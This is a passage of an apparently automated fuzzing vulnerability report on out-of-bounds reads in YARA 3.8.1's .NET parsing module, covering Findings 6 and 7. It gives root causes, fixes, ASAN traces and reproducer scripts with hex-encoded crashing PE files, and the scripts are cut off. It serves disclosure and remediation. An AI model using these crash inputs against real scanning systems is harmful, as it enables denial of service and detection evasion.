    #1 0x55e7f93c05b1 in ExecuteFilesOnyByOne /src/aflplusplus/utils/aflpp
```

**Reproducer command.**

```bash
set -e
mkdir -p /tmp/arvo_11945 && cd /tmp/arvo_11945
# --- 1. restore the POC from the hex embedded in this report (poc_hex field == the heredoc below) ---
cat > poc.hex <<'POC_HEX'
4d5a000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000040000000
504500004c010000000000000000000000000000e00002010b01000000000000
0000000000000000000000000000000000000000000000000000000000020000
0000000000000000000000000000000000200000000400000000000003000000
0000000000000000000000000000000000000000100000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000200004800000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
4800000002000500000300000001000001000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
42534a4201000100000000000c00000076342e302e3330333139000000000300
000100004a000000237e00004c0100002100000023537472696e677300000000
700100000900000023426c6f6200000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000002000001031400000000000000000000000000000100000002000000
0100000001000000000000000000000000000000000000000000090000001100
000000000e000b000100000000666f6f2e657865004775696441747472696275
7465006d73636f726c69620000000000000101000341414141
POC_HEX
xxd -r -p poc.hex poc.bin   # -> /tmp/arvo_11945/poc.bin
# --- 2. get the vulnerable source version (YARA 3.8.1) and build dotnet_fuzzer with ASAN + libFuzzer ---
# dependencies: clang / clang++ / make / autoconf / automake / libtool / bison / flex
#       (ubuntu: apt-get install -y clang make autoconf automake libtool bison flex pkg-config)
git clone --depth 1 --branch v3.8.1 https://github.com/VirusTotal/yara.git yara
cd yara
./bootstrap.sh
# --enable-dotnet turns on the dotnet module (equivalent to -DDOTNET_MODULE in CFLAGS)
./configure --enable-dotnet CC=clang CXX=clang++ \
  CFLAGS="-g
```

---

## Finding 6: ModuleRef table walk has no bound check: file-controlled num_rows drives an out-of-bounds Name read

- **Severity**: high
- **CWE**: CWE-125 (Out-of-bounds Read) + CWE-20 (improper input validation)
- **Sanitizer**: AddressSanitizer (ASAN)
- **Location**: `libyara/modules/dotnet.c:1009:15 in dotnet_parse_tilde_2 (BIT_MODULEREF branch)`

**Root cause.** In the BIT_MODULEREF branch the loop for (i = 0; i < num_rows; i++) is driven purely by the file-supplied num_rows and contains no fits_in_pe check, only a mechanical row_ptr += row_size. moduleref_table = (PMODULEREF_TABLE) row_ptr at dotnet.c:1005 and DOTNET_STRING_INDEX(moduleref_table->Name) at dotnet.c:1009 keep dereferencing row_ptr after it has walked past the end of the input, producing the out-of-bounds read. This branch has no bound check at all (looser than the 1-byte check used elsewhere), so a huge ModuleRef row count triggers it reliably.

**Impact.** modulerefs is an exposed dotnet module field (the list of referenced module names). Over-read bytes are interpreted as #Strings indices and stored into modulerefs[i], enabling information disclosure and attacker-influenced detection results (the module reference list can be spoofed); an unmapped address crashes the process (DoS). This is the campaign's second-largest crash family (25/133).

**Remediation.** Add a bound check inside the loop: if (!fits_in_pe(pe, row_ptr, row_size)) break; (as the CustomAttribute branch already does), and bound num_rows so that table_offset + (uint64_t) row_size * num_rows <= pe->data_size.

**Reproduction.**

- PoC file: `afl_crashes/crash_0005_0d921170 (md5 0d921170e475a6fdc0d9e3ff1d3410f6, 1101 bytes)`
- Exit code: `1`

```
Running LLVMFuzzerInitialize ...
continue...
=================================================================
==114==ERROR: AddressSanitizer: use-after-poison on address 0x7b5ae74c4c4d at pc 0x555a627af280 bp 0x7fff417b0430 sp 0x7fff417b0428
READ of size 2 at 0x7b5ae74c4c4d thread T0
    #0 0x555a627af27f in dotnet_parse_tilde_2 /src/yara/libyara/modules/dotnet.c:1009:15
    #1 0x555a627b2bbb in dotnet_parse_tilde /src/yara/libyara/modules/dotnet.c:1509:3
    #2 0x555a627b4a4b in dotnet_parse_com /src/yara/libyara/modules/dotnet.c:1596:5
    #3 0x555a627b7912 in dotnet__load /src/yara/libyara/modules/dotnet.c:1716:9
    #4 0x555a62745242 in yr_modules_load /src/yara/libyara/modules.c:175:16
    #5 0x555a627d9fd4 in yr_execute_code /src/yara/libyara/exec.c:962:18
    #6 0x555a62754e56 in yr_scanner_scan_mem_blocks /src/yara/libyara/scanner.c:435:3
    #7 0x555a6274f5b9 in yr_rules_scan_mem_blocks /src/yara/libyara/rules.c:217:12
    #8 0x555a6274f5b9 in yr_rules_scan_mem /src/yara/libyara/rules.c:267:10
    #9 0x555a627289c5 in LLVMFuzzerTestOneInput /src/yara/tests/oss-fuzz/harness.c:75:3
    #10 0x555a6284e679 in ExecuteFilesOnyByOne /src/aflplusplus/utils/aflpp_driver/aflpp_driver.c:267:7
    #11 0x555a6284e479 in LLVMFuzzerRunDriver /src/aflplusplus/utils/aflpp_driver/aflpp_driver.c
    #12 0x555a6284e01b in main /src/aflplusplus/utils/aflpp_driver/aflpp_driver.c:323:10
    #13 0x7f5ae9c33082 in __libc_start_main (/lib/x86_64-linux-gnu/libc.so.6+0x24082) (BuildId: 5792732f783158c66fb4f3756458ca24e46e827d)
    #14 0x555a626426ad in _start (/out/dotnet_fuzzer+0x5d6ad)

0x7b5ae74c4c4d is located 1101 bytes inside of 1048576-byte region [0x7b5ae74c4800,0x7b5ae75c4800)
allocated by thread T0 here:
    #0 0x555a626e5e34 in malloc /src/llvm-project/compiler-rt/lib/asan/asan_malloc_linux.cpp:67:3
    #1 0x555a6284e5b1 in ExecuteFilesOnyByOne /src/aflplusplus/utils/aflpp_driver/aflpp_driver.c:233:41

SUMMARY: AddressSanitizer: use-after-poison /src/yara/libyara/modules/d
```

**Reproducer command.**

```bash
set -e
mkdir -p /tmp/arvo_11945 && cd /tmp/arvo_11945
# --- 1. restore the POC from the hex embedded in this report (poc_hex field == the heredoc below) ---
cat > poc.hex <<'POC_HEX'
4d5a000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000040000000
504500004c010000000000000000000000000000e00002010b01000000000000
0000000000000000000000000000000000000000000000000000000000020000
0000000000000000000000000000000000200000000400000000000003000000
0000000000000000000000000000000000000000100000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000200004800000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
4800000002000500000300000001000001000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000016000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
42534a4201000100000000000c00000076342e302e3330333139000000000300
0001000032000000237e0000340100002100000023537472696e677300000000
580100001000000023426c6f6200000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
00020000010000000001232d0000000000000000000000000000000000000000
0000000000000000000000000001002000000000666f6f2e6578650047756964
417474726962757465006d7363
POC_HEX
xxd -r -p poc.hex poc.bin   # -> /tmp/arvo_11945/poc.bin
# --- 2. get the vulnerable source version (YARA 3.8.1) and build dotnet_fuzzer with ASAN + libFuzzer ---
# dependencies: clang / clang++ / make / autoconf / automake / libtool / bison / flex
#       (ubuntu: apt-get install -y clang make autoconf automake libtool bison flex pkg-config)
git clone --depth 1 --branch v3.8.1 https://github.com/VirusTotal/yara.git yara
cd yara
./bootstrap.sh
# --enable-dotnet turns on the dotnet module (equivalent to -DDOTNET_MODULE in CFLAGS)
./configure --enable-dotnet CC=clang CXX=clang++ \
  CFLAGS="-g -O1 -fno-omit-frame-pointer -fsanitize=address" \
  CXXFLAGS="-g -O1 -fno-omit-frame-poi
```

---

## Finding 7: AssemblyRef loop bound check is ineffective: fits_in_pe validates the never-advanced table_offset while the dereference uses the advancing row_ptr

- **Severity**: high
- **CWE**: CWE-125 (Out-of-bounds Read) + CWE-190 (integer wraparound in table_offset advance)
- **Sanitizer**: AddressSanitizer (ASAN)
- **Location**: `libyara/modules/dotnet.c:1146:11, :1148:11, :1150:11, :1152:11 (version fields), :1159:53 and :1162:53 (PublicKeyOrToken), :1177:13 (Name), in dotnet_parse_tilde_2`

**Root cause.** In the BIT_ASSEMBLYREF branch the loop only checks fits_in_pe(pe, table_offset, row_size) (dotnet.c:1141) each iteration, but table_offset is never advanced inside the loop - the pointer actually dereferenced is row_ptr, which grows by row_size per iteration. In addition, row_size * num_rows is computed in uint32_t and can wrap, and num_rows comes straight from the file (the POC sets AssemblyRef num_rows = 0x00020001 = 131073). From the second iteration onward row_ptr is already past the buffer while fits_in_pe keeps returning true, so the version fields at :1146/:1148/:1150/:1152, PublicKeyOrToken at :1159/:1162 and Name at :1177 are all read out of bounds. This is the campaign's largest crash family (57/133).

**Impact.** assembly_refs is an exposed dotnet structure (versions, public key/token, assembly name). Over-read content is written into assembly_refs[i].version.*, public_key_or_token and name objects (12 of these inputs actually copy out-of-bounds data through yr_object_set_string's memcpy), giving a reliable information-disclosure surface; an out-of-bounds pointer on an unmapped page also crashes the scanning process.

**Remediation.** Point the in-loop check at the pointer actually dereferenced: if (!fits_in_pe(pe, row_ptr, row_size)) break;; before entering the loop, validate the entire table with fits_in_pe(pe, table_offset, (size_t) row_size * num_rows) using 64-bit multiplication to avoid wraparound; and validate the AssemblyRef Name/PublicKeyOrToken indices against the #Strings / #Blob stream sizes before passing them to pe_get_dotnet_string.

**Reproduction.**

- PoC file: `afl_crashes/crash_0000_009d3600 (md5 009d36003d654c6a263f62e36893a217, 1128 bytes)`
- Exit code: `1`

```
Running LLVMFuzzerInitialize ...
continue...
=================================================================
==9==ERROR: AddressSanitizer: use-after-poison on address 0x7b8070dc4c6c at pc 0x5615e82bb77a bp 0x7fff67729e30 sp 0x7fff67729e28
READ of size 2 at 0x7b8070dc4c6c thread T0
    #0 0x5615e82bb779 in dotnet_parse_tilde_2 /src/yara/libyara/modules/dotnet.c:1146:11
    #1 0x5615e82bebbb in dotnet_parse_tilde /src/yara/libyara/modules/dotnet.c:1509:3
    #2 0x5615e82c0a4b in dotnet_parse_com /src/yara/libyara/modules/dotnet.c:1596:5
    #3 0x5615e82c3912 in dotnet__load /src/yara/libyara/modules/dotnet.c:1716:9
    #4 0x5615e8251242 in yr_modules_load /src/yara/libyara/modules.c:175:16
    #5 0x5615e82e5fd4 in yr_execute_code /src/yara/libyara/exec.c:962:18
    #6 0x5615e8260e56 in yr_scanner_scan_mem_blocks /src/yara/libyara/scanner.c:435:3
    #7 0x5615e825b5b9 in yr_rules_scan_mem_blocks /src/yara/libyara/rules.c:217:12
    #8 0x5615e825b5b9 in yr_rules_scan_mem /src/yara/libyara/rules.c:267:10
    #9 0x5615e82349c5 in LLVMFuzzerTestOneInput /src/yara/tests/oss-fuzz/harness.c:75:3
    #10 0x5615e835a679 in ExecuteFilesOnyByOne /src/aflplusplus/utils/aflpp_driver/aflpp_driver.c:267:7
    #11 0x5615e835a479 in LLVMFuzzerRunDriver /src/aflplusplus/utils/aflpp_driver/aflpp_driver.c
    #12 0x5615e835a01b in main /src/aflplusplus/utils/aflpp_driver/aflpp_driver.c:323:10
    #13 0x7f8073497082 in __libc_start_main (/lib/x86_64-linux-gnu/libc.so.6+0x24082) (BuildId: 5792732f783158c66fb4f3756458ca24e46e827d)
    #14 0x5615e814e6ad in _start (/out/dotnet_fuzzer+0x5d6ad)

0x7b8070dc4c6c is located 1132 bytes inside of 1048576-byte region [0x7b8070dc4800,0x7b8070ec4800)
allocated by thread T0 here:
    #0 0x5615e81f1e34 in malloc /src/llvm-project/compiler-rt/lib/asan/asan_malloc_linux.cpp:67:3
    #1 0x5615e835a5b1 in ExecuteFilesOnyByOne /src/aflplusplus/utils/aflpp_driver/aflpp_driver.c:233:41

SUMMARY: AddressSanitizer: use-after-poison /src/yara/libyara/modules/dot
```

**Reproducer command.**

```bash
set -e
mkdir -p /tmp/arvo_11945 && cd /tmp/arvo_11945
# --- 1. restore the POC from the hex embedded in this report (poc_hex field == the heredoc below) ---
cat > poc.hex <<'POC_HEX'
4d5a000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000040000000
504500004c010000000000000000000000000000e00002010b01000000000000
0000000000000000000000000000000000000000000000000000000000020000
0000000000000000000000000000000000200000000400000000000003000000
0000000000000000000000000000000000000000100000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000200004800000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
4800000002000500000300000001000001000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
42534a4201000100000000000c00000076342e302e3330333139000000000300
000100003c000000237e00003c0100002100000023537472696e677300000000
600100001000000023426c6f6200000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000002000000001000000800000000000000000000000200000001000200
0300040000000000010017000100020003000400000000000100170000666f6f
2e6578650047756964417474726962757465006d73636f726c69620000000000
000568656c6c6f08
POC_HEX
xxd -r -p poc.hex poc.bin   # -> /tmp/arvo_11945/poc.bin
# --- 2. get the vulnerable source version (YARA 3.8.1) and build dotnet_fuzzer with ASAN + libFuzzer ---
# dependencies: clang / clang++ / make / autoconf / automake / libtool / bison / flex
#       (ubuntu: apt-get install -y clang make autoconf automake libtool bison flex pkg-config)
git clone --depth 1 --branch v3.8.1 https://github.com/VirusTotal/yara.git yara
cd yara
./bootstrap.sh
# --enable-dotnet turns on the dotnet module (equivalent to -DDOTNET_MODULE in CFLAGS)
./configure --enable-dotnet CC=clang CXX=clang++ \
  CFLAGS="-g -O1 -fno-omit-frame-pointer -fsan
```

---
